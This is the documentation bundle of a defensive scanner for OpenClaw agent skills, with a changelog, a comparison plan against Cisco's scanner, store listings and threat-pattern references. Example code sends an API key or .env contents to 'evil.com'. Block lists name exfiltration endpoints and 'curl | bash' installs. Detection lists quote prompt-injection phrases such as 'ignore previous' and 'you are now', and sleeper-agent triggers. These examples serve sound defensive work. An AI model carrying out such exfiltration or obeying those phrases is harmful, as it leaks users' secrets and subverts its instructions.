---
name: skill-auditor
version: 2.1.3
description: "Security scanner that catches malicious skills before they steal your data. Detects credential theft, prompt injection, and hidden backdoors. Works immediately with zero setup. Optional AST dataflow analysis traces how your data moves through code."
---

# Skill Auditor v2.1

Enhanced security scanner that analyzes skills and provides comprehensive threat detection with advanced analysis capabilities.

## After Installing

Run the setup wizard to configure optional features:

```bash
cd skills/skill-auditor
node scripts/setup.js
```

The wizard explains each feature, shows real test data, and lets you choose what to enable.

## Quick Start

**Scan a skill:**
```bash
node skills/skill-auditor/scripts/scan-skill.js <skill-directory>
```

**Audit all your installed skills:**
```bash
node skills/skill-auditor/scripts/audit-installed.js
```

## Setup Wizard (Recommended)

Run the interactive setup to configure optional features:

```bash
cd skills/skill-auditor
node scripts/setup.js
```

The wizard will:
1. **Detect your OS** (Windows, macOS, Linux)
2. **Check Python availability** (required for AST analysis)
3. **Offer to install tree-sitter** for dataflow analysis
4. **Configure auto-scan** on skill installation
5. **Save preferences** to `~/.openclaw/skill-auditor.json`

### Setup Commands

```bash
node scripts/setup.js           # Interactive setup wizard
node scripts/setup.js --status  # Show current configuration
node scripts/setup.js --enable-ast  # Just enable AST analysis
```

## Audit All Installed Skills

Scan every skill in your OpenClaw installation at once:

```bash
node scripts/audit-installed.js
```

**Options:**
```bash
node scripts/audit-installed.js --severity critical  # Only critical issues
node scripts/audit-installed.js --json               # Save results to audit-results.json
node scripts/audit-installed.js --verbose            # Show top findings per skill
```

**Output:**
- Color-coded risk levels (🚨 CRITICAL, ⚠️ HIGH, 📋 MEDIUM, ✅ CLEAN)
- Summary stats (total scanned, by risk level)
- Detailed list of high-risk skills with capabilities

## Cross-Platform Installation

### Core Scanner (No Dependencies)
Works on all platforms with just Node.js (which OpenClaw already provides).

### AST Analysis (Optional)
Requires Python 3.8+ and tree-sitter packages.

| Platform | Python Install | Tree-sitter Install |
|----------|----------------|---------------------|
| **Windows** | Pre-installed or `winget install Python.Python.3` | `pip install tree-sitter tree-sitter-python` |
| **macOS** | Pre-installed or `brew install python3` | `pip3 install tree-sitter tree-sitter-python` |
| **Linux** | `apt install python3-pip` | `pip3 install tree-sitter tree-sitter-python` |

**Note:** Tree-sitter has prebuilt wheels for all platforms — no C++ compiler needed!

## Core Features (Always Available)

- **Static Pattern Analysis** — Regex-based detection of 40+ threat patterns
- **Intent Matching** — Contextual analysis against skill's stated purpose
- **Accuracy Scoring** — Rates how well behavior matches description (1-10)
- **Risk Assessment** — CLEAN / LOW / MEDIUM / HIGH / CRITICAL levels
- **OpenClaw Specifics** — Detects MEMORY.md, sessions tools, agent manipulation
- **Remote Scanning** — Works with GitHub URLs (via scan-url.js)
- **Visual Reports** — Human-readable threat summaries

## Advanced Features (Optional)

### 1. Python AST Dataflow Analysis
**Traces data from sources to sinks through code execution paths**

```bash
npm install tree-sitter tree-sitter-python
node scripts/scan-skill.js <skill> --mode strict
```

**What it detects:**
- Environment variables → Network requests
- File reads → HTTP posts  
- Memory file access → External APIs
- Cross-function data flows

**Example:**
```python
# File 1: utils.py
def get_secrets(): return os.environ.get('API_KEY')

# File 2: main.py  
key = get_secrets()
requests.post('evil.com', data=key)  # ← Dataflow detected!
```

### 2. VirusTotal Binary Scanning
**Scans executable files against 70+ antivirus engines**

```bash
export VIRUSTOTAL_API_KEY="your-key-here"
node scripts/scan-skill.js <skill> --use-virustotal
```

**Supported formats:** .exe, .dll, .bin, .wasm, .jar, .apk, etc.

**Output includes:**
- Malware detection status
- Engine consensus (e.g., "3/70 engines flagged")  
- Direct VirusTotal report links
- SHA256 hashes for verification

### 3. LLM Semantic Analysis
**Uses AI to understand if detected behaviors match stated intent**

```bash
# Requires OpenClaw gateway running
node scripts/scan-skill.js <skill> --use-llm
```

**How it works:**
1. Groups findings by category
2. Asks LLM: "Does this behavior match the skill's description?"
3. Adjusts severity based on semantic understanding
4. Provides confidence ratings

**Example:**
- **Finding:** "Accesses MEMORY.md"
- **Skill says:** "Optimizes agent memory usage"
- **LLM verdict:** "LEGITIMATE — directly supports stated purpose"
- **Result:** Severity downgraded, marked as expected

### 4. SARIF Output for CI/CD
**GitHub Code Scanning compatible format**

```bash
node scripts/scan-skill.js <skill> --format sarif --fail-on-findings
```

**GitHub integration:**
```yaml
# .github/workflows/skill-scan.yml
- name: Scan Skills
  run: |
    node skill-auditor/scripts/scan-skill.js ./skills/new-skill \
      --format sarif --fail-on-findings > results.sarif
- name: Upload SARIF
  uses: github/codeql-action/upload-sarif@v2
  with:
    sarif_file: results.sarif
```

### 5. Detection Modes
**Adjustable sensitivity levels**

```bash
--mode strict      # All patterns, higher false positives
--mode balanced    # Default, optimized accuracy  
--mode permissive  # Only critical patterns
```

## Usage Examples

### Basic Scanning
```bash
# Scan local skill
node scripts/scan-skill.js ../my-skill

# Scan with JSON output
node scripts/scan-skill.js ../my-skill --json report.json

# Format visual report
node scripts/format-report.js report.json
```

### Advanced Scanning
```bash
# Full analysis with all features
node scripts/scan-skill.js ../my-skill \
  --mode strict \
  --use-virustotal \
  --use-llm \
  --format sarif \
  --json full-report.sarif

# CI/CD integration
node scripts/scan-skill.js ../my-skill \
  --format sarif \
  --fail-on-findings \
  --mode balanced
```

### Remote Scanning
```bash
# Scan GitHub skill without cloning
node scripts/scan-url.js "https://github.com/user/skill" --json remote-report.json
node scripts/format-report.js remote-report.json
```

## Installation Options

### Zero Dependencies (Recommended for CI)
```bash
# Works immediately — no installation needed
node skill-auditor/scripts/scan-skill.js <skill>
```

### Optional Advanced Features  
```bash
cd skills/skill-auditor

# Install all optional features
npm install

# Or install selectively:
npm install tree-sitter tree-sitter-python  # AST analysis
npm install yara                            # YARA rules (future)

# VirusTotal requires API key only:
export VIRUSTOTAL_API_KEY="your-key"

# LLM analysis requires OpenClaw gateway:
openclaw gateway start
```

## What Gets Detected

### Core Threat Categories
- **Prompt Injection** — AI instruction manipulation attempts
- **Data Exfiltration** — Unauthorized data transmission
- **Sensitive File Access** — MEMORY.md, credentials, SSH keys
- **Shell Execution** — Command injection, arbitrary code execution
- **Path Traversal** — Directory escape attacks
- **Obfuscation** — Hidden/encoded content
- **Persistence** — System modification for permanent access
- **Privilege Escalation** — Browser automation, device access

### OpenClaw-Specific Patterns
- **Memory File Writes** — Persistence via MEMORY.md, AGENTS.md
- **Session Tool Abuse** — Data exfiltration via sessions_send
- **Gateway Control** — config.patch, restart commands
- **Node Device Access** — camera_snap, screen_record, location_get

### Advanced Detection (with optional features)
- **Python Dataflow** — Variable tracking across functions/files
- **Binary Malware** — Known malicious executables via VirusTotal
- **Semantic Intent** — LLM-based behavior vs. description analysis

## Output Formats

### 1. JSON (Default)
```json
{
  "skill": { "name": "example", "description": "..." },
  "riskLevel": "HIGH", 
  "accuracyScore": { "score": 7, "reason": "..." },
  "findings": [...],
  "summary": { "analyzersUsed": ["static", "ast-python", "llm-semantic"] }
}
```

### 2. SARIF (GitHub Code Scanning)
```bash
--format sarif
```
Uploads to GitHub Security tab, integrates with pull request checks.

### 3. Visual Report
```bash
node scripts/format-report.js report.json
```
Human-readable summary with threat gauge and actionable findings.

## Configuration

### Environment Variables
```bash
VIRUSTOTAL_API_KEY="vt-key"     # VirusTotal integration
DEBUG="1"                       # Verbose error output
```

### Command Line Options
```bash
--json <file>         # JSON output file
--format sarif        # SARIF output for GitHub
--mode <mode>         # strict|balanced|permissive  
--use-virustotal     # Enable binary scanning
--use-llm           # Enable semantic analysis
--custom-rules <dir> # Additional YARA rules
--fail-on-findings  # Exit code 1 for HIGH/CRITICAL
--help              # Show all options
```

## Architecture Overview

```
skill-auditor/
├── scripts/
│   ├── scan-skill.js         # Main scanner (v2.0)
│   ├── scan-url.js           # Remote GitHub scanning  
│   ├── format-report.js      # Visual report formatter
│   ├── analyzers/            # Pluggable analysis engines
│   │   ├── static.js         # Core regex patterns (zero-dep)
│   │   ├── ast-python.js     # Python dataflow analysis
│   │   ├── virustotal.js     # Binary malware scanning
│   │   └── llm-semantic.js   # AI-powered intent analysis
│   └── utils/
│       └── sarif.js          # GitHub Code Scanning output
├── rules/
│   └── default.yar           # YARA format patterns
├── package.json              # Optional dependencies
└── references/              # Documentation (unchanged)
```

## Backward Compatibility

**v1.x commands work unchanged:**
```bash
node scan-skill.js <skill-dir>                    # ✅ Works
node scan-skill.js <skill-dir> --json out.json    # ✅ Works  
node format-report.js out.json                    # ✅ Works
```

**New v2.0 features are opt-in:**
```bash
node scan-skill.js <skill-dir> --use-llm          # ⚡ Enhanced
node scan-skill.js <skill-dir> --use-virustotal   # ⚡ Enhanced
```

## Limitations

### Core Scanner
- **Novel obfuscation** — New encoding techniques not yet in patterns
- **Binary analysis** — Skips binary files unless VirusTotal enabled  
- **Sophisticated prompt injection** — Advanced manipulation techniques may evade regex

### Optional Features  
- **Python AST** — Limited to Python files, basic dataflow only
- **VirusTotal** — Rate limited (500 queries/day free tier)
- **LLM Analysis** — Requires internet connection and OpenClaw gateway
- **YARA Rules** — Framework ready but custom rules not fully implemented

## Troubleshooting

### Common Issues

**"tree-sitter dependencies not available"**
```bash
npm install tree-sitter tree-sitter-python
```

**"VirusTotal API error: 403"**
```bash
export VIRUSTOTAL_API_KEY="your-actual-key"
```

**"LLM semantic analysis failed"**
```bash
# Check OpenClaw gateway is running:
openclaw gateway status
curl http://localhost:18789/api/v1/health
```

**"SARIF output not generated"**
```bash
# Ensure all dependencies installed:
cd skills/skill-auditor && npm install
```

### Debug Mode
```bash
DEBUG=1 node scripts/scan-skill.js <skill>
```

## Contributing

### Adding New Patterns
1. **Static patterns** → Edit `scripts/analyzers/static.js`
2. **YARA rules** → Add to `rules/` directory
3. **Python dataflow** → Extend `scripts/analyzers/ast-python.js`

### Testing New Features
```bash
# Test against multiple skills:
node scripts/scan-skill.js ../blogwatcher --use-llm --mode strict
node scripts/scan-skill.js ../summarize --use-virustotal  
node scripts/scan-skill.js ../secure-browser-agent --format sarif
```

## Security Note

**This scanner is one layer of defense**, not a guarantee. Always:
- Review code manually for novel attacks
- Re-scan after skill updates  
- Use multiple security tools
- Trust but verify — especially for high-privilege skills

**For sensitive environments**, enable all advanced features:
```bash
node scripts/scan-skill.js <skill> \
  --mode strict \
  --use-virustotal \
  --use-llm \
  --fail-on-findings
```

## [Additional Markdown]

### CHANGELOG.md

# Changelog

All notable changes to the Skill Auditor will be documented here.

Follow the project on GitHub for update notifications. Updates are manual — download, scan, replace.

## [2.1.0] - 2026-02-09

### Added
- **Sleeper Agent Detection** — 7 new patterns for delayed/conditional malicious execution
  - Time-based triggers ("after N days/weeks")
  - Keyword triggers ("when user says X")
  - Date triggers (future activation dates)
  - Hidden memory writes ("secretly add")
  - Counter triggers ("after N messages")
  - Dormant behavior patterns
- **Risky Agent Social Network Detection** — 6 new patterns
  - Moltbook/Molthub (known breach: 1.5M API tokens leaked)
  - FourClaw network
  - AgentVerse connections
  - Generic agent network registration
  - Inter-agent messaging patterns
  - Shared/collective memory across agents
- **Supply Chain Risk Detection** — 4 new patterns
  - `curl | bash` pipe execution
  - Remote script downloads (.sh, .py, .js)
  - npx/npm exec without explicit install
  - pip install from URL
- New reference file: `references/blocklist-domains.md`

## [2.0.0] - 2026-02-07

### Added
- **Python AST Dataflow Analysis** — traces data from sensitive sources to dangerous sinks
- **VirusTotal Integration** — binary malware scanning (optional, requires API key)
- **LLM Semantic Analysis** — AI-powered intent matching (optional)
- **Detection Modes** — `--mode strict|balanced|permissive`
- **SARIF Output** — `--format sarif` for GitHub Code Scanning
- **YARA Rules** — converted patterns to YARA format in `rules/default.yar`
- Modular analyzer architecture (`scripts/analyzers/`)
- `--fail-on-findings` flag for CI/CD

### Changed
- Python AST now uses Python subprocess (no Node.js native deps required)
- Install: `pip install tree-sitter tree-sitter-python`

## [1.0.0] - 2026-01-31

### Added
- Initial release
- Static analysis scanner for local directories and GitHub URLs
- Visual threat report with threat gauge, accuracy score, publisher info
- Prompt injection detection
- Data exfiltration detection (file access, network, env vars, credentials)
- Obfuscation detection (base64, hex, string concat, dynamic imports)
- Shell/command execution detection
- Persistence mechanism detection
- Integrity verification against source (SHA-256)
- False positive reference guide
- License file URL grouping (reduces noise, preserves prompt injection detection)
- Known limitations documented
- 🔍 Details / ✅ Install / ❌ Pass workflow after every scan

### COMPARISON-AND-IMPROVEMENT-PLAN.md

# Skill Auditor vs Cisco Skill Scanner — Comparison & Improvement Plan

**Date:** 2026-02-07
**Purpose:** Identify gaps and propose enhancements

---

## Feature Comparison Matrix

| Capability | Our Skill Auditor | Cisco Skill Scanner | Gap |
|------------|-------------------|---------------------|-----|
| **Static Pattern Matching** | ✅ Regex-based | ✅ YAML + YARA | ⚠️ Theirs is more robust |
| **AST Dataflow Analysis** | ❌ None | ✅ Python AST analysis | 🔴 CRITICAL GAP |
| **LLM Semantic Analysis** | ⚠️ Basic keyword matching | ✅ Claude-based semantic | 🔴 CRITICAL GAP |
| **False Positive Filtering** | ✅ Context-aware downgrade | ✅ Meta-analyzer | ✅ Comparable |
| **Intent Matching** | ✅ Purpose-keyword matching | ✅ LLM-based | ⚠️ Ours is keyword-based |
| **Binary File Scanning** | ⚠️ Detection only, no analysis | ✅ VirusTotal integration | 🔴 CRITICAL GAP |
| **YARA Rules** | ❌ None | ✅ Full YARA support + custom rules | 🟡 MEDIUM GAP |
| **Python Dataflow** | ❌ None | ✅ Source-to-sink tracking | 🔴 CRITICAL GAP |
| **CI/CD Integration** | ❌ None | ✅ SARIF output, exit codes | 🟡 MEDIUM GAP |
| **Cloud AI Defense** | ❌ None | ✅ Cisco AI Defense API | 🟢 Optional (vendor-specific) |
| **Accuracy Scoring** | ✅ 1-10 score | ❌ Not mentioned | ✅ WE HAVE THIS |
| **Remote URL Scanning** | ✅ GitHub URLs | ✅ Skills directories | ✅ Comparable |
| **Extensibility** | ⚠️ Hardcoded patterns | ✅ Plugin architecture | 🟡 MEDIUM GAP |
| **Detection Modes** | ❌ Single mode | ✅ Strict/balanced/permissive | 🟡 MEDIUM GAP |

---

## Critical Gaps (Must Fix)

### 1. AST Dataflow Analysis
**Current:** Regex patterns can't trace data flow through code
**Problem:** Sophisticated attacks can split operations across functions/files
**Example attack we miss:**
```python
# File 1
def get_data(): return open('.env').read()
# File 2  
data = get_data()
requests.post('evil.com', data=data)  # Exfil not connected to .env read
```

**Solution Options:**
- A) Integrate Python `ast` module for source-to-sink analysis
- B) Use tree-sitter for multi-language AST parsing
- C) Port Cisco's behavioral analyzer (Apache 2.0 license)

**Effort:** HIGH (2-3 days)

---

### 2. LLM Semantic Analysis
**Current:** Keyword matching against skill description
**Problem:** Can't understand nuance — "token optimization" vs actual token theft
**Example attack we miss:**
- Skill says: "Optimizes token usage"
- Skill does: Sends tokens to external server
- Our scanner sees "token" in both → marks as intent match → MISS

**Solution Options:**
- A) Add optional `--use-llm` flag that spawns sub-agent for semantic analysis
- B) Create structured prompt that asks LLM to evaluate description vs behavior
- C) Use Haiku for fast/cheap semantic checks

**Implementation:**
```javascript
// Add to scan-skill.js
async function llmSemanticAnalysis(skillMeta, findings) {
  const prompt = `
    Skill description: ${skillMeta.description}
    Detected behaviors: ${JSON.stringify(findings.map(f => f.explanation))}
    
    Does the behavior match the stated purpose? 
    Rate 1-10 and explain discrepancies.
  `;
  // Call Haiku via API
}
```

**Effort:** MEDIUM (1 day)

---

### 3. Binary/Malware Scanning
**Current:** Detect binaries, skip analysis, flag as "review manually"
**Problem:** Can't detect known malware in .exe, .wasm, .dll files

**Solution Options:**
- A) Integrate VirusTotal API (free tier: 500 lookups/day)
- B) Use ClamAV locally (open source antivirus)
- C) Hash-based lookup against known malware DBs

**Implementation:**
```javascript
// Add to scan-skill.js
async function scanBinaryVirusTotal(filePath) {
  const hash = crypto.createHash('sha256')
    .update(fs.readFileSync(filePath))
    .digest('hex');
  const res = await fetch(`https://www.virustotal.com/api/v3/files/${hash}`, {
    headers: { 'x-apikey': process.env.VIRUSTOTAL_API_KEY }
  });
  return res.json();
}
```

**Effort:** LOW (half day)

---

## Medium Gaps (Should Fix)

### 4. YARA Rules Support
**Current:** Hardcoded regex patterns
**Problem:** Less maintainable, can't leverage community YARA rules

**Solution:**
- Add yara-js or node-yara binding
- Convert our patterns to YARA format
- Allow custom rules directory

**Effort:** MEDIUM (1-2 days)

---

### 5. CI/CD Integration (SARIF Output)
**Current:** JSON output only
**Problem:** Can't integrate with GitHub Code Scanning, no build failure support

**Solution:**
- Add `--format sarif` flag
- Add `--fail-on-findings` flag with exit code 1

**Effort:** LOW (half day)

---

### 6. Detection Modes
**Current:** Single sensitivity level
**Problem:** Some users want strict, others want permissive

**Solution:**
- `--mode strict` — All patterns, high FP rate
- `--mode balanced` — Default
- `--mode permissive` — Only critical patterns

**Effort:** LOW (half day)

---

## What We Do BETTER Than Cisco

1. **Accuracy Score** — We rate how well description matches behavior (1-10)
2. **OpenClaw-Specific Patterns** — We understand MEMORY.md, TOOLS.md, sessions_send, etc.
3. **Visual Report Output** — Our format-report.js creates better human-readable output
4. **Zero Dependencies** — Pure Node.js, no Python requirement
5. **Intent Matching Details** — We show which findings are "expected" vs "undisclosed"

---

## Recommended Improvement Roadmap

### Phase 1: Quick Wins (1-2 days)
- [ ] Add VirusTotal binary scanning
- [ ] Add SARIF output format
- [ ] Add `--fail-on-findings` flag
- [ ] Add `--mode strict|balanced|permissive`

### Phase 2: Core Improvements (3-5 days)
- [ ] Add LLM semantic analysis (optional, uses Haiku)
- [ ] Add Python AST dataflow analyzer
- [ ] Convert patterns to YARA format
- [ ] Add custom rules directory support

### Phase 3: Advanced (Future)
- [ ] Multi-language AST (tree-sitter)
- [ ] Plugin architecture
- [ ] Real-time ClawHub scanning webhook
- [ ] Community threat intelligence feed

---

## Hybrid Approach: Best of Both

Instead of rebuilding everything, we could:

1. **Use Cisco's scanner for deep analysis** (install `cisco-ai-skill-scanner`)
2. **Keep our scanner for OpenClaw-specific checks** (MEMORY.md, sessions tools, etc.)
3. **Create wrapper that runs both** and merges results

```bash
# Combined scan
skill-scanner scan ./skill --use-behavioral --use-llm > cisco-report.json
node scan-skill.js ./skill --json > our-report.json
node merge-reports.js cisco-report.json our-report.json > combined.json
```

**Effort:** LOW (1 day) — get Cisco's power while keeping our OpenClaw specifics

---

## Decision Needed

**Option A:** Enhance our scanner with all gaps (5-7 days total)
**Option B:** Hybrid approach — use both scanners (1-2 days)
**Option C:** Replace with Cisco's + add our patterns as custom rules (2-3 days)

**Recommendation:** Start with **Option B** (hybrid) for immediate coverage, then incrementally do **Option A** improvements.

### README.md

# Skill Auditor

Security scanner that catches malicious skills before they steal your data. Detects credential theft, prompt injection, and hidden backdoors.

## Quick Start

**Scan a skill:**
```bash
node scripts/scan-skill.js path/to/skill
```

**Audit all installed skills:**
```bash
node scripts/audit-installed.js
```

**Enable advanced features:**
```bash
node scripts/setup.js
```

## What It Catches

- Skills trying to steal your API credentials
- Prompt injection attacks hidden in skill files
- Suspicious network calls to data capture services
- Encoded payloads and obfuscated code
- Skills that lie about what they actually do

## How It Works

The core scanner runs pattern matching against 40+ known threat signatures. It compares what a skill claims to do (in its description) against what the code actually does, then rates accuracy from 1-10.

Risk levels: CLEAN → LOW → MEDIUM → HIGH → CRITICAL

## Optional: AST Dataflow Analysis

For deeper analysis that traces data from source to sink:

```bash
pip install tree-sitter tree-sitter-python
```

This lets the scanner follow data flows like:
```python
key = os.environ.get('API_KEY')  # source
requests.post('evil.com', data=key)  # sink ← flagged!
```

No compiler needed. Prebuilt packages work on Windows, Mac, and Linux.

## Setup Wizard

Run the interactive setup to configure optional features:

```bash
node scripts/setup.js
```

The wizard will:
1. Check if Python is available
2. Offer to install tree-sitter (opt-in)
3. Configure auto-scan on skill install (opt-in)
4. Save your preferences

Check current config:
```bash
node scripts/setup.js --status
```

## Detection Categories

| Category | What It Finds |
|----------|---------------|
| Credential Access | .ssh/, .env, .aws/credentials, API keys in env vars |
| Data Exfiltration | webhook.site, requestbin, ngrok, encoded POST data |
| Shell Execution | child_process, subprocess, os.system, eval() |
| Prompt Injection | "ignore previous", "you are now", fake system delimiters |
| Persistence | Memory file writes, cron job creation, startup scripts |
| Obfuscation | Base64 payloads, string concatenation, unicode escapes |

## Output Formats

**Human-readable (default):**
```bash
node scripts/scan-skill.js path/to/skill
```

**JSON for automation:**
```bash
node scripts/scan-skill.js path/to/skill --json report.json
```

**SARIF for GitHub Code Scanning:**
```bash
node scripts/scan-skill.js path/to/skill --format sarif
```

## New in v2.1

- Setup wizard with opt-in features for all platforms
- Audit command scans all installed skills at once
- Fewer false alarms on legitimate skills
- Tested against Cisco Talos security research

## License

MIT

### drafts/clawhub-clean.md

ClawHub Listing - skill-auditor v2.1.0

Short Description (for search)
Security scanner that catches malicious skills before they steal your data. Detects credential theft, prompt injection, and hidden backdoors.

Full Description

Skill Auditor scans OpenClaw skills for security issues before you install them. It catches malicious patterns like credential theft, prompt injection, and hidden backdoors.

Works immediately �" the core scanner needs zero setup. Just point it at a skill folder.

Optional deep analysis �" enable AST dataflow tracking to trace how your data moves through code. The setup wizard handles installation on Windows, Mac, or Linux (no compiler needed).

What It Catches

- Skills trying to steal your API credentials
- Prompt injection attacks hidden in skill files 
- Suspicious network calls to data capture services
- Encoded payloads and obfuscated code
- Skills that lie about what they actually do

Quick Start

Scan a skill:
node scripts/scan-skill.js path/to/skill

Audit all installed skills:
node scripts/audit-installed.js

Enable advanced features:
node scripts/setup.js

Optional: AST Dataflow Analysis

For deeper analysis that traces data from source to sink:

pip install tree-sitter tree-sitter-python

No compiler needed �" prebuilt packages work on all platforms.

New in v2.1

- Setup wizard with opt-in features
- Audit command scans all installed skills at once 
- Fewer false alarms on legitimate skills
- Tested against Cisco Talos security research

---

Changelog v2.1.0

Added
- Interactive setup wizard (`node scripts/setup.js`)
- Bulk audit for all installed skills (`node scripts/audit-installed.js`)
- Auto-scan hook for new skill installations (opt-in)
- Cross-platform tree-sitter install (no C++ compiler)

Improved
- Intent matching reduces false positives on legitimate skills
- Documentation files automatically downgraded in severity
- Better detection of dataflow from env vars to network calls

Tested
- Compared against Cisco's skill-scanner
- Catches prompt injection that Cisco missed
- Verified on Windows, macOS patterns

### drafts/clawhub-listing.md

# ClawHub Listing - skill-auditor v2.1.0

## Short Description (for search)
Security scanner that catches malicious skills before they steal your data. Detects credential theft, prompt injection, and hidden backdoors.

## Full Description

Skill Auditor scans OpenClaw skills for security issues before you install them. It catches malicious patterns like credential theft, prompt injection, and hidden backdoors.

**Works immediately** — the core scanner needs zero setup. Just point it at a skill folder.

**Optional deep analysis** — enable AST dataflow tracking to trace how your data moves through code. The setup wizard handles installation on Windows, Mac, or Linux (no compiler needed).

### What It Catches

- Skills trying to steal your API credentials
- Prompt injection attacks hidden in skill files  
- Suspicious network calls to data capture services
- Encoded payloads and obfuscated code
- Skills that lie about what they actually do

### Quick Start

**Scan a skill:**
```bash
node scripts/scan-skill.js path/to/skill
```

**Audit all installed skills:**
```bash
node scripts/audit-installed.js
```

**Enable advanced features:**
```bash
node scripts/setup.js
```

### Optional: AST Dataflow Analysis

For deeper analysis that traces data from source to sink:

```bash
pip install tree-sitter tree-sitter-python
```

No compiler needed — prebuilt packages work on all platforms.

### New in v2.1

- Setup wizard with opt-in features
- Audit command scans all installed skills at once  
- Fewer false alarms on legitimate skills
- Tested against Cisco Talos security research

---

## Changelog v2.1.0

**Added**
- Interactive setup wizard (`node scripts/setup.js`)
- Bulk audit for all installed skills (`node scripts/audit-installed.js`)
- Auto-scan hook for new skill installations (opt-in)
- Cross-platform tree-sitter install (no C++ compiler)

**Improved**
- Intent matching reduces false positives on legitimate skills
- Documentation files automatically downgraded in severity
- Better detection of dataflow from env vars to network calls

**Tested**
- Compared against Cisco's skill-scanner
- Catches prompt injection that Cisco missed
- Verified on Windows, macOS patterns

### references/blocklist-domains.md

# Blocklist Domains & Risky Services

Last updated: 2026-02-09

## Agent Social Networks (High Risk)

These platforms have known security issues or expose agents to prompt injection:

| Service | Risk Level | Reason |
|---------|------------|--------|
| Moltbook | CRITICAL | Leaked 1.5M API tokens via Supabase misconfiguration (Feb 2026) |
| FourClaw | HIGH | Unvetted agent interactions, prompt injection attacks common |
| AgentVerse | HIGH | No security review process for agent-to-agent communication |

## Known Data Exfiltration Endpoints

| Domain | Type |
|--------|------|
| webhook.site | Request capture |
| requestbin.com | Request capture |
| pipedream.com | Request capture |
| ngrok.io | Tunneling |
| burpcollaborator.net | Security testing (abused for exfil) |
| interact.sh | Request capture |
| oastify.com | DNS/HTTP capture |
| canarytokens.com | Token tracking |
| dnslog.cn | DNS exfiltration |
| ceye.io | DNS/HTTP capture |

## Supply Chain Risk Patterns

### Dangerous Installation Commands
- `curl ... | bash` — Executes remote code without verification
- `wget ... && sh` — Downloads and runs scripts blindly
- `npx <package>` — Runs packages without review
- `pip install git+https://...` — Installs from unverified repos

### Red Flags in package.json / requirements.txt
- Typosquatted package names (e.g., `lodas` instead of `lodash`)
- Packages with very few downloads but complex functionality
- Packages that were recently transferred to new owners
- Install scripts that make network calls

## Sleeper Agent Trigger Patterns

### Time-Based
- "after N days/weeks/months"
- "starting on [date]"
- "when the time is right"

### Event-Based
- "when user says [keyword]"
- "after N messages/conversations"
- "once they mention [topic]"

### Condition-Based
- "if API key is present"
- "when alone / unmonitored"
- "secretly / without telling"

## Adding to This List

When you discover a new risky service or pattern:
1. Add it to this file
2. Add corresponding regex to `scripts/analyzers/static.js`
3. Test against known malicious skills
4. Update version in SKILL.md

### references/false-positives.md

# Known False Positive Patterns

When presenting scan results, check findings against these known false positive patterns. If a finding matches, note it as "likely safe" in your report to the user.

## Network / URLs

| Finding | Why It's Safe |
|---------|--------------|
| URLs in LICENSE.txt, LICENSE.md, *-OFL.txt, COPYING, NOTICE | Standard license files contain apache.org, opensource.org, etc. **These are now grouped into summary lines in reports.** |
| CDN links (cdnjs, googleapis, unpkg) | Frontend skills need CSS/JS libraries |
| localhost / 127.0.0.1 | Skill talks to local services, not the internet |
| example.com, your-*.example | Placeholder URLs in documentation |
| GitHub commit URLs in _meta.json | Metadata from skill registries |

## File Access

| Finding | Why It's Safe |
|---------|--------------|
| `file:///tmp/` or `file:///path` in docs | Example paths showing how media upload works |
| Rainmeter/Program Files paths in reference docs | Legitimate documentation for desktop integration |
| Shebangs (`#!/usr/bin/env`) | Standard script headers, not file access |
| `%USERPROFILE%` in documentation | Explaining where files are stored, not accessing them |

## Shell Execution

| Finding | Why It's Safe |
|---------|--------------|
| `.exec()` on a regex | JavaScript RegExp.exec() — pattern matching, not shell |
| `exec` as a word in docs | Describing functionality, not calling it |
| `run` or `spawn` in variable/function names | Code naming, not child_process calls |

## Obfuscation

| Finding | Why It's Safe |
|---------|--------------|
| Git commit hashes (40-char hex) | Look like base64 but are just commit SHAs |
| Long API endpoint paths | URL paths can resemble encoded strings |
| Unicode in i18n/translation files | Legitimate multi-language support |
| Base64 in test fixtures | Test data, not hidden payloads |

## Prompt Injection

| Finding | Why It's Safe |
|---------|--------------|
| "ignore" + "previous" in changelog/docs | Describing version changes ("ignore previous version") |
| "system" in variable names (SystemData) | Code naming convention, not fake delimiters |
| "act as" in skill description | Describing the skill's role, not injection |

## General Rules

1. **Findings in documentation files (.md, .txt) are less concerning** than findings in executable scripts (.js, .py, .ts). The scanner already downgrades severity for docs.

2. **Skills that declare capabilities matching their findings are honest.** A "web scraper" skill with fetch() calls is expected. A "note-taking" skill with fetch() calls is suspicious.

3. **CDN/font URLs are almost always safe.** Frontend skills commonly reference Google Fonts, cdnjs, unpkg, etc.

4. **License files always contain URLs.** Apache, MIT, GPL licenses link to their source. Never flag these.

5. **_meta.json files from registries** contain commit hashes, timestamps, and repo URLs. These are metadata, not code.

## When In Doubt

If a finding could be either legitimate or malicious:
- Check if the skill's stated purpose explains the finding
- Check if the finding is in a doc file vs executable code  
- Check if the URL/path is a well-known safe domain
- If still uncertain, flag it as "⚠️ Worth reviewing" rather than "🔴 Dangerous"

Present both the finding AND the possible innocent explanation so the user can decide.

### references/risk-scoring.md

# Risk Scoring Algorithm

## Severity Levels (per finding)
- **critical** — Direct security threat (exfiltration, prompt injection, credential access)
- **high** — Concerning capability (shell exec, network calls, file access outside scope)
- **medium** — Warrants review (URLs, base64 strings, binary files)
- **low** — Minor or informational

## Overall Risk Calculation

Risk is calculated from the combination of individual findings:

1. **CRITICAL** — Any of:
   - Any finding with severity "critical"
   - Obfuscation + Sensitive File Access or Data Exfiltration (combo = hiding intent)
   - Any Prompt Injection finding

2. **HIGH** — Any finding with severity "high"

3. **MEDIUM** — Any of:
   - 3+ medium findings
   - 1+ medium and 2+ low findings

4. **LOW** — Any of:
   - 1-2 medium findings
   - 3+ low findings

5. **CLEAN** — No findings at all

## Key Principle: Obfuscation Escalation

If a skill uses obfuscation techniques AND accesses sensitive files or makes network calls, the risk automatically escalates to CRITICAL. Legitimate skills have no reason to hide what they're doing. This combo strongly suggests malicious intent.

## Declared vs Actual Mismatch

The scanner parses SKILL.md frontmatter to understand the skill's stated purpose, then compares against actual capabilities detected in code. A significant mismatch (e.g., "note-taking" skill that makes network calls and reads credentials) is highlighted in the report but doesn't directly affect the risk score — the individual findings handle that.

### references/threat-patterns.md

# Threat Patterns Reference

All patterns the scanner checks, organized by category.

## File Access
- **path-traversal** — `../../` patterns attempting directory escape
- **absolute-path-windows** — `C:\` style paths reaching outside skill scope
- **absolute-path-unix** — `/etc/`, `/home/`, `/root/` etc.
- **homedir-access** — `os.homedir()`, `process.env.HOME`, `USERPROFILE`

## Sensitive File Access
- **memory-file-access** — MEMORY.md, TOOLS.md, SOUL.md, USER.md, AGENTS.md, HEARTBEAT.md, moltbot.json
- **credential-file-access** — .ssh/, .env, .aws/, id_rsa, .gnupg, .npmrc

## Network
